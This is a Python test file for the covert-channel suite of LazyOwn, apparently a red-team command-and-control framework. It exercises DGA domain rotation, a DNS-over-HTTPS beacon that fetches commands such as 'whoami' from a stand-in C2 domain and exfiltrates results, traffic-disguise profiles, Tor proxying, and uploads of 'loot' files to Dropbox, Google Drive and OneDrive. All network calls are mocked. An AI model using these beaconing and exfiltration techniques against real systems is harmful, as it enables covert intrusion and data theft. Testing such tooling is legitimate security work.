"""Tests for the LazyOwn covert channel suite (DoH beacon, DGA, HTTP profile,
cloud exfiltration).

Covers:
    - modules/dga.py: deterministic domain generation, rotation windows,
      validation, decoy pool
    - modules/doh_beacon.py: TXT unwrap, DoH JSON parsing, check-in and
      result sending over mocked DoH responses, DGA integration
    - modules/c2_profile_engine.py: HttpProfile rotation, wrap/unwrap,
      validation, engine composition
    - modules/cloud_exfil.py: config parsing, queueing, mocked uploads,
      queue flushing
"""

from __future__ import annotations

import base64
import json
from datetime import UTC, datetime

import pytest

from modules.c2_profile_engine import (
    HttpProfile,
    ProfileEngine,
    ProfileValidator,
)
from modules.cloud_exfil import CloudExfilConfig, CloudExfilManager
from modules.dga import DECOY_DOMAINS, DgaGenerator, domain_for_window
from modules.doh_beacon import DoHBeacon, unwrap_txt


class TestDgaGenerator:
    def test_deterministic_same_secret_same_domain(self):
        left = DgaGenerator(seed_secret="shared-secret")
        right = DgaGenerator(seed_secret="shared-secret")
        assert left.current_domain() == right.current_domain()

    def test_different_seeds_diverge(self):
        left = DgaGenerator(seed_secret="alpha")
        right = DgaGenerator(seed_secret="beta")
        assert left.current_domain() != right.current_domain()

    def test_window_derivation_is_stable(self):
        generator = DgaGenerator(seed_secret="s", window_seconds=3600)
        when = datetime(2026, 6, 1, 12, 0, 0, tzinfo=UTC)
        window = generator.current_window(when)
        assert generator.domain_for(window) == generator.domain_for(window)
        assert generator.domain_for(window) != generator.domain_for(window + 1)

    def test_domain_for_window_stateless_helper(self):
        left = domain_for_window("k", 42)
        right = domain_for_window("k", 42)
        assert left == right
        assert left.endswith(".com")

    def test_domain_schedule_count_and_order(self):
        generator = DgaGenerator(seed_secret="sched")
        schedule = generator.domain_schedule(5)
        assert len(schedule) == 5
        assert len(set(schedule)) == 5

    def test_validate_domain_accepts_current(self):
        generator = DgaGenerator(seed_secret="valid")
        assert generator.validate_domain(generator.current_domain())

    def test_validate_domain_rejects_unknown(self):
        generator = DgaGenerator(seed_secret="valid")
        assert not generator.validate_domain("totally-unknown.example")

    def test_decoy_pool_default(self):
        generator = DgaGenerator(seed_secret="d")
        assert DECOY_DOMAINS[0] in generator.decoy_pool()

    def test_invalid_configuration_raises(self):
        with pytest.raises(ValueError):
            DgaGenerator(seed_secret="x", window_seconds=0)
        with pytest.raises(ValueError):
            DgaGenerator(seed_secret="x", label_length=0)
        with pytest.raises(ValueError):
            DgaGenerator(seed_secret="x", alphabet="")
        with pytest.raises(ValueError):
            DgaGenerator(seed_secret="")


def _doh_document(texts: list[str], status: int = 0) -> dict:
    answers = [{"name": "x", "type": 16, "TTL": 300, "data": text} for text in texts]
    return {"Status": status, "Answer": answers}


class TestDoHBeacon:
    def _beacon(self, **overrides) -> DoHBeacon:
        kwargs = {"domain": "c2.example.com", "sleep_seconds": 1, "jitter_percent": 0}
        kwargs.update(overrides)
        return DoHBeacon(**kwargs)

    def test_unwrap_txt_strips_prefix_and_suffix(self):
        wrapped = "<html>base32payloadhere</html>"
        assert unwrap_txt(wrapped, wrap_prefix="<html>", wrap_suffix="</html>") == "base32payloadhere"
        assert unwrap_txt("plain", wrap_prefix="<html>") == "plain"

    def test_txt_from_doh_answer_joins_quoted_parts(self):
        from modules.doh_beacon import _txt_from_doh_answer

        joined = _txt_from_doh_answer({"type": 16, "data": '"part1" "part2"'})
        assert joined == "part1part2"
        assert _txt_from_doh_answer({"type": 16, "data": '"whole"'}) == "whole"

    def test_dga_domain_rotation(self):
        beacon = self._beacon(dga_seed="rotate-me")
        fixed = self._beacon()
        assert beacon.current_domain.endswith(".com")
        assert beacon.current_domain != fixed.current_domain

    def test_check_in_decodes_plain_command(self, monkeypatch):
        beacon = self._beacon()
        encoded = base64.b32encode(b"whoami").decode().rstrip("=").lower()
        document = _doh_document([f'"{encoded}"'])
        captured: dict = {}

        class FakeResponse:
            status_code = 200

            def json(self):
                return document

        def fake_get(url, **kwargs):
            captured["url"] = url
            captured["params"] = kwargs.get("params") or {}
            return FakeResponse()

        import requests

        monkeypatch.setattr(requests, "get", fake_get)
        assert beacon.check_in() == "whoami"
        assert captured["params"]["name"].startswith("hb.")

    def test_check_in_encrypted_roundtrip(self, monkeypatch):
        from cryptography.fernet import Fernet

        key = Fernet.generate_key().decode()
        beacon = self._beacon(encryption_key=key)
        fernet = Fernet(key)
        token = fernet.encrypt(b"hostname -a")
        encoded = base64.b32encode(token).decode().rstrip("=").lower()
        document = _doh_document([f'"{encoded}"'])

        class FakeResponse:
            status_code = 200

            def json(self):
                return document

        monkeypatch.setattr("requests.get", lambda url, **kwargs: FakeResponse())
        assert beacon.check_in() == "hostname -a"

    def test_check_in_silent_when_no_answers(self, monkeypatch):
        class FakeResponse:
            status_code = 200

            def json(self):
                return {"Status": 0, "Answer": []}

        monkeypatch.setattr("requests.get", lambda url, **kwargs: FakeResponse())
        assert self._beacon().check_in() is None

    def test_check_in_rejects_bad_status(self, monkeypatch):
        class FakeResponse:
            status_code = 200

            def json(self):
                return _doh_document(['"AAAA"'], status=3)

        monkeypatch.setattr("requests.get", lambda url, **kwargs: FakeResponse())
        assert self._beacon().check_in() is None

    def test_send_result_chunks_reach_resolver(self, monkeypatch):
        beacon = self._beacon()
        queries: list[str] = []

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"Status": 0, "Answer": []}

        def fake_get(url, **kwargs):
            queries.append((kwargs.get("params") or {}).get("name", ""))
            return FakeResponse()

        monkeypatch.setattr(requests_lib(), "get", fake_get)
        sent = beacon.send_result("id", "output", 0)
        assert sent == len(queries)
        assert queries[0].startswith("rx.")

    def test_uri_and_ua_rotation(self, monkeypatch):
        beacon = self._beacon(
            resolver_url="https://resolver.example.com",
            uri_pool=["/a", "/b"],
            user_agents=["UA1", "UA2"],
        )
        urls: list[str] = []

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"Status": 0, "Answer": []}

        def fake_get(url, **kwargs):
            urls.append(url)
            return FakeResponse()

        monkeypatch.setattr(requests_lib(), "get", fake_get)
        beacon.send_result("id", "output", 0)
        assert any("/a" in url for url in urls) or any("/b" in url for url in urls)

    def test_declared_resolver_path_stays_verbatim(self, monkeypatch):
        """A resolver that already declares its JSON path is never rewritten."""
        beacon = self._beacon(
            resolver_url="https://dns.google/resolve",
            uri_pool=["/a", "/b"],
        )
        urls: list[str] = []

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"Status": 0, "Answer": []}

        def fake_get(url, **kwargs):
            urls.append(url)
            return FakeResponse()

        monkeypatch.setattr(requests_lib(), "get", fake_get)
        beacon.send_result("id", "output", 0)
        assert all(url.startswith("https://dns.google/resolve") for url in urls)
        assert not any("/a" in url or "/b" in url for url in urls)

    def test_proxy_forwarded(self, monkeypatch):
        beacon = self._beacon(proxy="socks5://127.0.0.1:9050")
        seen: dict = {}

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"Status": 0, "Answer": []}

        def fake_get(url, **kwargs):
            seen.update(kwargs)
            return FakeResponse()

        monkeypatch.setattr(requests_lib(), "get", fake_get)
        beacon.check_in()
        assert seen.get("proxies", {}).get("https") == "socks5://127.0.0.1:9050"


def requests_lib():
    import requests

    return requests


class TestHttpProfile:
    def test_next_uri_round_robin(self):
        profile = HttpProfile(enabled=True, uri_pool=["/a", "/b", "/c"])
        sequence = [profile.next_uri() for _ in range(4)]
        assert sequence == ["/a", "/b", "/c", "/a"]

    def test_next_uri_empty_pool(self):
        profile = HttpProfile(enabled=True)
        assert profile.next_uri() == ""

    def test_wrap_unwrap_roundtrip(self):
        profile = HttpProfile(enabled=True, wrap_prefix="<?php // ", wrap_suffix=" // ?>")
        assert profile.unwrap(profile.wrap("payload")) == "payload"

    def test_unwrap_noop_without_wrap(self):
        profile = HttpProfile(enabled=True)
        assert profile.unwrap("data") == "data"

    def test_next_user_agent(self):
        profile = HttpProfile(enabled=True, user_agents=["UA1", "UA2"])
        assert profile.next_user_agent() in {"UA1", "UA2"}

    def test_validation_rejects_relative_uris(self):
        errors = ProfileValidator.validate_http(HttpProfile(enabled=True, uri_pool=["relative"]))
        assert any("must start with '/'" in error for error in errors)

    def test_validation_skips_disabled(self):
        assert ProfileValidator.validate_http(HttpProfile(enabled=False, uri_pool=["relative"])) == []

    def test_engine_composition(self):
        engine = ProfileEngine.from_dict(
            {
                "c2_http": {
                    "enabled": True,
                    "user_agents": ["UA1"],
                    "uri_pool": ["/x"],
                    "wrap_prefix": "<!--",
                }
            }
        )
        assert engine.http_profile.enabled is True
        assert engine.http_profile.next_uri() == "/x"
        assert "http" in engine.get_all_profiles_dict()

    def test_roundtrip_serialization(self):
        profile = HttpProfile(enabled=True, uri_pool=["/x"], wrap_suffix="-->")
        restored = HttpProfile.from_dict(profile.to_dict())
        assert restored.to_dict() == profile.to_dict()


class TestCloudExfil:
    def _config(self, tmp_path, **overrides) -> CloudExfilConfig:
        defaults = {
            "enabled": True,
            "provider": "dropbox",
            "tokens": {"dropbox": "token-1"},
            "queue_dir": str(tmp_path / "queue"),
        }
        defaults.update(overrides)
        return CloudExfilConfig.from_dict(defaults)

    def test_from_payload_parses_section(self):
        config = CloudExfilConfig.from_payload(
            {"cloud_exfil": {"enabled": True, "provider": "gdrive", "tokens": {"gdrive": "t"}}}
        )
        assert config.enabled is True
        assert config.provider == "gdrive"

    def test_unknown_provider_falls_back_to_dropbox(self):
        config = CloudExfilConfig.from_dict({"provider": "mega"})
        assert config.provider == "dropbox"

    def test_disabled_is_error(self, tmp_path):
        config = self._config(tmp_path, enabled=False)
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload("x.txt")
        assert outcome["status"] == "error"

    def test_missing_file_is_error(self, tmp_path):
        config = self._config(tmp_path)
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload("nope.txt")
        assert outcome["status"] == "error"
        assert "not found" in outcome["detail"]

    def test_missing_token_queues_file(self, tmp_path):
        source = tmp_path / "loot.txt"
        source.write_text("data")
        config = self._config(tmp_path, provider="gdrive", tokens={"dropbox": "t"})
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload(str(source))
        assert outcome["status"] == "queued"
        queued = list((tmp_path / "queue").iterdir())
        assert len(queued) == 1

    def test_upload_dropbox_success(self, tmp_path, monkeypatch):
        source = tmp_path / "loot.txt"
        source.write_text("data")
        calls: dict = {}

        class FakeResponse:
            status_code = 200

        def fake_post(url, **kwargs):
            calls["url"] = url
            calls["headers"] = kwargs.get("headers", {})
            return FakeResponse()

        monkeypatch.setattr("requests.post", fake_post)
        config = self._config(tmp_path)
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload(str(source))
        assert outcome["status"] == "uploaded"
        assert "content.dropboxapi.com" in calls["url"]
        assert calls["headers"]["Authorization"] == "Bearer token-1"

    def test_upload_gdrive_success(self, tmp_path, monkeypatch):
        source = tmp_path / "loot.txt"
        source.write_text("data")

        class FakeResponse:
            status_code = 200

        monkeypatch.setattr("requests.post", lambda url, **kwargs: FakeResponse())
        config = self._config(tmp_path, provider="gdrive", tokens={"gdrive": "g"})
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload(str(source))
        assert outcome["status"] == "uploaded"

    def test_upload_onedrive_success(self, tmp_path, monkeypatch):
        source = tmp_path / "loot.txt"
        source.write_text("data")

        class FakeResponse:
            status_code = 201

        monkeypatch.setattr("requests.put", lambda url, **kwargs: FakeResponse())
        config = self._config(tmp_path, provider="onedrive", tokens={"onedrive": "o"})
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload(str(source))
        assert outcome["status"] == "uploaded"

    def test_transport_error_queues_file(self, tmp_path, monkeypatch):
        source = tmp_path / "loot.txt"
        source.write_text("data")

        def fake_post(url, **kwargs):
            raise ConnectionError("offline")

        monkeypatch.setattr("requests.post", fake_post)
        config = self._config(tmp_path)
        outcome = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).upload(str(source))
        assert outcome["status"] == "queued"
        assert "offline" in outcome["detail"]

    def test_flush_queue_uploads_and_cleans(self, tmp_path, monkeypatch):
        queue_dir = tmp_path / "queue"
        queue_dir.mkdir()
        staged = queue_dir / "123_loot.txt"
        staged.write_text("data")

        class FakeResponse:
            status_code = 200

        monkeypatch.setattr("requests.post", lambda url, **kwargs: FakeResponse())
        config = self._config(tmp_path)
        summary = CloudExfilManager(config, log_path=str(tmp_path / "log.jsonl")).flush_queue()
        assert summary["uploaded"] == 1
        assert not staged.exists()

    def test_audit_log_written(self, tmp_path, monkeypatch):
        source = tmp_path / "loot.txt"
        source.write_text("data")

        class FakeResponse:
            status_code = 200

        monkeypatch.setattr("requests.post", lambda url, **kwargs: FakeResponse())
        log_path = tmp_path / "log.jsonl"
        config = self._config(tmp_path)
        CloudExfilManager(config, log_path=str(log_path)).upload(str(source))
        rows = [json.loads(line) for line in log_path.read_text().splitlines()]
        assert rows[-1]["status"] == "uploaded"
        assert "timestamp" in rows[-1]
